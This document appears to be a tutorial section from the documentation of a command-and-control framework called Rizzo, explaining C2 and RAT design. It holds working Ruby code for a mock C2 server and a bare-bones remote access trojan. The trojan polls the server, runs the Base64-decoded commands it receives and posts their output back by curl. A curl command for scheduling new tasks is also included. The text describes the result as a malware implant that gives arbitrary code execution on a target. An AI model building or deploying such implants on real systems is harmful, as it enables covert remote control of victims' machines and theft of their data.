## C2 Server
This is an API server that allows operators to generate payloads, list active RATs, schedule instructions for RATs, and view instruction output. At the absolute minimum, the C2 Server needs to take instructions from the operator, serve those instructions to RATs, and collect the ouput from those instructions. For demo purposes, we have a C2 server that implements the following REST API routes:

POST /rats/:ratID/add_task - Sets a new instruction for the RAT to run

GET /rats/:ratID/get_task - Gets the next instruction for the RAT to run

POST /tasks/:taskID/task_io - Sends the output from the instruction back to the C2 Server

The add_task route is used by operators to schedule a new task for a RAT. Each RAT only needs to be able to recieve new instuctions, via the get_task route, and return task data, via the task_io route.

Note that both the get_task and task_io routes both send data to, and recieve data from the C2 server. In the case of get_task, we send a small chunk of data (the RAT's ID), and recieve a larger chunck data (the next task instructions). In the case of task_io, we send a larger chunk of data in the POST body (the task output), and recieve a smaller chunk of data (always the word 'success' in our example C2 Server below). However, the response body from our POST request can also utilized to send larger chunks of data back to the RAT for additional processing. This becomes useful when we want to implement special purpose implants, like File Explorers, and Proxies. Therefore, you can think of the get_task route as Input/Output (I/O) for the RAT itself, to recieve instructions, and task_io as the I/O for a particular task.

To play along, you can run this mock C2 Server... written in Ruby of course ;)
```ruby
require 'webrick'
require 'base64'
include WEBrick

#comment the following patch to increase console logs
module WEBrick
  class HTTPServer
    def access_log(a, b, c)
      nil
    end
  end
end

server = WEBrick::HTTPServer.new :Port => 1337

# create a global var for the current commands.
$commands = {}

class RestServlet < HTTPServlet::AbstractServlet
 def do_GET(req,res)
   rat = req.path[1..-1].split('/')[2]
   if $commands[rat] == '' then
     res.body = ''
   else
     #set command to whoami if it's our first time seeing this RAT ID call home
     if $commands[rat] == nil then
       $commands[rat] = "whoami"
     end
     #send RAT the current command
     task_id = (0...5).map{(97+ rand(26)).chr}.join
     puts "sending '#{$commands[rat]}' command to rat:#{rat} via task_id:#{task_id}"
     res.body = "#{task_id}:#{Base64.encode64($commands[rat])}"
     $commands[rat] = ''
   end
 end

 def do_POST(req,res)
   id = req.path[1..-1].split('/')[2]
   verb = req.path[1..-1].split('/')[3]
   #allow us to change the command with a special POST request
   #curl -X POST -d 'id' http://localhost:1337/rats/rat123/add_task
   if verb == 'add_task' then
     puts "scheduling '#{req.body}' command for rat:#{id}"
     $commands[id] = req.body
   else
     puts "task_id #{id} responded with #{Base64.decode64(req.body)}"
     res.body = 'success'
   end
 end
end

#send all trafic to our servlet
server.mount('/', RestServlet)
#define a trap to exit on CTRL-C
trap 'INT' do server.shutdown end
#start the Station!
server.start
```

That's a C2 Server?! Yes, it only collects 'whoami' data at first, and allows anyone with the right URL to define the next command with curl, but please take a moment to appreciate how powerful a simple REST API can be...

Bare bones RAT code:
```ruby
require 'base64'
while true
  task = `curl -s http://localhost:1337/api/rats/myrat123/get_task`
  if task != '' then
    task_id = task.split(':')[0]
    task = task.split(':')[1]
    output = `#{Base64.decode64(task)}`
    `curl -s -X POST -d "#{Base64.encode64(output)}" http://localhost:1337/api/tasks/#{task_id}/task_io`
  end
  sleep 5
end
```

By running the above RAT, we achieve arbitrary code execution on the target system. The operator can specify the next command to run using curl:

`curl -X POST -d 'id' http://localhost:1337/api/rats/myrat123/add_task`

Note that as a matter of convention, each instruction from the C2 Server, or 'task', is given a unique task ID. Because RATs may need to process special characters in their instuctions, each instruction is also Base64 encoded in transit. Each task_id and task instruction is delivered in a ':' seperated pair to minimize and simplify processing these two values.

Unfortunately, this RAT's communications are unencrypted, the C2 server is clearly identifiable from the RAT's code, anyone can control our RAT with the right curl command, there is no logging, no way to protect the RAT from antivirus heuristics, and our remote shell is extremely limited. However, this RAT does demonsrtate the bare minimum requirements for a malware implant: 

Download -> Execute -> Upload -> Repeat

In the following sections, we will explore a more robust aproach to C2 design to address common operational pitfalls, starting with the common mistake of having RATs that call back directly to the C2 Server.

Unlike many other C2 frameworks, Rizzo RATs do not communicate directly with the C2 server. Instead, communication with RATs is facilitated through the use of "Stations". This allows the C2 server to be treated as semi-permanent infrastructure. C2 Server API calls remain simple and consistent, while Stations may implement communication strategies with RATs that are arbitrarily complex. Operators can implement Station code in the language of their choice, and easily modify the details of how data is passed back and forth with the RATs.